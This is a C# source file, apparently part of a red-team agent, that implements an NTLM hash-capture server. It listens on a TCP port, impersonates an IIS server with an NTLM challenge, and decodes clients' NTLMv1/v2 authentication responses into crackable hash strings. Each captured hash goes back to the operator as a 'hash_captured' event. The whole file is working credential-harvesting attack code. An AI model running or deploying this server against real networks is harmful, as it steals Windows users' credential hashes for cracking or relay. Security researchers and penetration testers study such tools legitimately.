using Agent.Interfaces;
using Agent.Models;
using System.Net;
using System.Net.Sockets;
using System.Text;
using System.Text.Json.Serialization;

namespace Agent
{
    internal sealed class FarmerEventOutput
    {
        [JsonPropertyName("event")]
        public string Event { get; set; } = string.Empty;

        [JsonPropertyName("port")]
        [JsonIgnore(Condition = JsonIgnoreCondition.WhenWritingNull)]
        public int? Port { get; set; }

        [JsonPropertyName("hash")]
        [JsonIgnore(Condition = JsonIgnoreCondition.WhenWritingNull)]
        public string? Hash { get; set; }

        [JsonPropertyName("error")]
        [JsonIgnore(Condition = JsonIgnoreCondition.WhenWritingNull)]
        public string? Error { get; set; }
    }

    [JsonSourceGenerationOptions(WriteIndented = false)]
    [JsonSerializable(typeof(FarmerEventOutput))]
    internal partial class FarmerJsonContext : JsonSerializerContext
    {
    }

    public class FarmerServer
    {
        private ILogger logger { get; set; }
        private IMessageManager messageManager { get; set; }
        private TcpListener? _listener;
        private volatile bool _stopping;
        private readonly Action? _onStopped;
        private string task_id { get; set; }
        public int ListeningPort { get; private set; }

        public FarmerServer(ILogger logger, IMessageManager manager, string task_id, Action? onStopped = null)
        {
            this.logger = logger;
            this.messageManager = manager;
            this.task_id = task_id;
            this._onStopped = onStopped;
        }

        public void Initialize(int port)
        {
            _stopping = false;
            var listener = new TcpListener(IPAddress.Any, port);
            listener.Start();
            _listener = listener;
            ListeningPort = ((IPEndPoint)listener.LocalEndpoint).Port;

            ThreadPool.QueueUserWorkItem(this.ListenerWorker, null);
        }

        public void Stop()
        {
            _stopping = true;
            TcpListener? listener = Interlocked.Exchange(ref _listener, null);
            listener?.Stop();
        }

        private void ListenerWorker(object? token)
        {
            bool errored = false;
            try
            {
                while (!_stopping)
                {
                    TcpListener? listener = Volatile.Read(ref _listener);
                    if (listener is null)
                    {
                        break;
                    }

                    try
                    {
                        var client = listener.AcceptTcpClient();
                        ThreadPool.QueueUserWorkItem(this.HandleClientWorker, client);
                    }
                    catch (Exception e)
                    {
                        if (_stopping || e is ObjectDisposedException || e.ToString().Contains("WSACancelBlockingCall"))
                        {
                            break;
                        }

                        errored = true;
                        this.messageManager.WriteNdJson(
                            this.task_id,
                            new ErrorOutput { Error = e.Message, Code = "farmer_listener_error" },
                            StructuredOutputJsonContext.Default.ErrorOutput,
                            completed: true,
                            status: "error");
                        break;
                    }
                }
            }
            finally
            {
                try
                {
                    if (!errored)
                    {
                        this.messageManager.WriteNdJson(
                            this.task_id,
                            new FarmerEventOutput { Event = "stopped", Port = ListeningPort },
                            FarmerJsonContext.Default.FarmerEventOutput);
                        this.messageManager.WriteComplete(this.task_id);
                    }
                }
                finally
                {
                    _onStopped?.Invoke();
                }
            }
        }

        // some bits of this are borrowed from GetNTLM internal tool by xpn
        private void HandleClientWorker(object? token)
        {
            if (token is not TcpClient client)
            {
                return;
            }

            try
            {
                using (client)
                {
                    var stream = client.GetStream();
                    using var reader = new StreamReader(stream);
                    var writer = new StreamWriter(stream);
                    var requestFinished = 0;
                    var method = "";
                    var uri = "";
                    var httpver = "";
                    var state = 0;

                    var headers = new Dictionary<string, string>();

                    while (requestFinished == 0)
                    {
                        var lineInput = reader.ReadLine();
                        if (lineInput is null)
                        {
                            break;
                        }

                        if (state == 0)
                        {
                            var line = lineInput.Split(' ');
                            if (line.Length < 3)
                            {
                                break;
                            }

                            method = line[0];
                            uri = line[1];
                            httpver = line[2];
                            state = 1;
                        }
                        else if (lineInput == "")
                        {
                            requestFinished = 1;
                            var body = "";
                            var response = HandleWebRequest(method, uri, httpver, headers, body);

                            writer.Write(response);
                            writer.Flush();
                            // Wait to slow things down then close socket
                            Thread.Sleep(3000);
                            client.Close();
                        }
                        else
                        {
                            int colonIndex = lineInput.IndexOf(':');
                            if (colonIndex > 0)
                            {
                                string headerName = lineInput[..colonIndex].Trim().ToLowerInvariant();
                                string headerValue = lineInput[(colonIndex + 1)..].TrimStart();
                                headers[headerName] = headerValue;
                            }
                        }
                    }
                }
            }
            catch (Exception e)
            {
                if (_stopping || e is ObjectDisposedException || e.ToString().Contains("WSACancelBlockingCall"))
                {
                    return;
                }

                this.messageManager.WriteNdJson(
                    this.task_id,
                    new FarmerEventOutput { Event = "error", Error = e.Message },
                    FarmerJsonContext.Default.FarmerEventOutput);
            }
        }

        private string HandleWebRequest(string method, string uri, string httpVersion, Dictionary<string, string> headers, string body)
        {
            if (!headers.ContainsKey("authorization"))
            {
                return "HTTP/1.0 401 Unauthorized\r\nServer: Microsoft-IIS/6.0\r\nContent-Type: text/html\r\nWWW-Authenticate: NTLM\r\nX-Powered-By: ASP.NET\r\nConnection: Close\r\nContent-Length: 0\r\n\r\n";
            }

            var auth = headers["authorization"].Split(' ', StringSplitOptions.RemoveEmptyEntries);
            if (auth.Length >= 2 && auth[0] == "NTLM")
            {
                byte[] ntlmHash = Convert.FromBase64String(auth[1].TrimStart());
                if (ntlmHash.Length > 8 && ntlmHash[8] == 3)
                {
                    var ntlmHashString = DecodeNTLM(ntlmHash);
                    this.messageManager.WriteNdJson(
                        this.task_id,
                        new FarmerEventOutput
                        {
                            Event = "hash_captured",
                            Hash = ntlmHashString,
                        },
                        FarmerJsonContext.Default.FarmerEventOutput);
                    return "HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nConnection: Close\r\nContent-Length: 11\r\n\r\nNot Found\r\n";
                }
            }

            // Send NTLM Challenge Response
            return "HTTP/1.1 401 Unauthorized\r\nServer: Microsoft-IIS/6.0\r\nContent-Type: text/html\r\nWWW-Authenticate: NTLM TlRMTVNTUAACAAAABgAGADgAAAAFAomiESIzRFVmd4gAAAAAAAAAAIAAgAA+AAAABQLODgAAAA9TAE0AQgACAAYAUwBNAEIAAQAWAFMATQBCAC0AVABPAE8ATABLAEkAVAAEABIAcwBtAGIALgBsAG8AYwBhAGwAAwAoAHMAZQByAHYAZQByADIAMAAwADMALgBzAG0AYgAuAGwAbwBjAGEAbAAFABIAcwBtAGIALgBsAG8AYwBhAGwAAAAAAA==\r\nConnection: Close\r\nContent-Length: 0\r\n\r\n";
        }

        private string DecodeNTLM(byte[] NTLM)
        {
            var LMHash_len = BitConverter.ToInt16(NTLM, 12);
            var LMHash_offset = BitConverter.ToInt16(NTLM, 16);
            var LMHash = NTLM.Skip(LMHash_offset).Take(LMHash_len).ToArray();
            var NTHash_len = BitConverter.ToInt16(NTLM, 20);
            var NTHash_offset = BitConverter.ToInt16(NTLM, 24);
            var NTHash = NTLM.Skip(NTHash_offset).Take(NTHash_len).ToArray();
            var User_len = BitConverter.ToInt16(NTLM, 36);
            var User_offset = BitConverter.ToInt16(NTLM, 40);
            var User = NTLM.Skip(User_offset).Take(User_len).ToArray();
            var UserString = Encoding.Unicode.GetString(User);

            if (NTHash_len == 24)
            {  // NTLMv1
                var HostName_len = BitConverter.ToInt16(NTLM, 46);
                var HostName_offset = BitConverter.ToInt16(NTLM, 48);
                var HostName = NTLM.Skip(HostName_offset).Take(HostName_len).ToArray();
                var HostNameString = Encoding.Unicode.GetString(HostName);
                var LMHashString = BitConverter.ToString(LMHash).Replace("-", "");
                var NTHashString = BitConverter.ToString(NTHash).Replace("-", "");
                return UserString + "::" + HostNameString + ":" + LMHashString + ":" + NTHashString + ":1122334455667788";
            }
            else if (NTHash_len > 24)
            { // NTLMv2
                var Domain_len = BitConverter.ToInt16(NTLM, 28);
                var Domain_offset = BitConverter.ToInt16(NTLM, 32);
                var Domain = NTLM.Skip(Domain_offset).Take(Domain_len).ToArray();
                var DomainString = Encoding.Unicode.GetString(Domain);

                var NTHash_part1 = BitConverter.ToString(NTHash.Take(16).ToArray()).Replace("-", "");
                var NTHash_part2 = BitConverter.ToString(NTHash.Skip(16).Take(NTLM.Length).ToArray()).Replace("-", "");
                return UserString + "::" + DomainString + ":1122334455667788:" + NTHash_part1 + ":" + NTHash_part2;
            }
            return "";
        }
    }
}
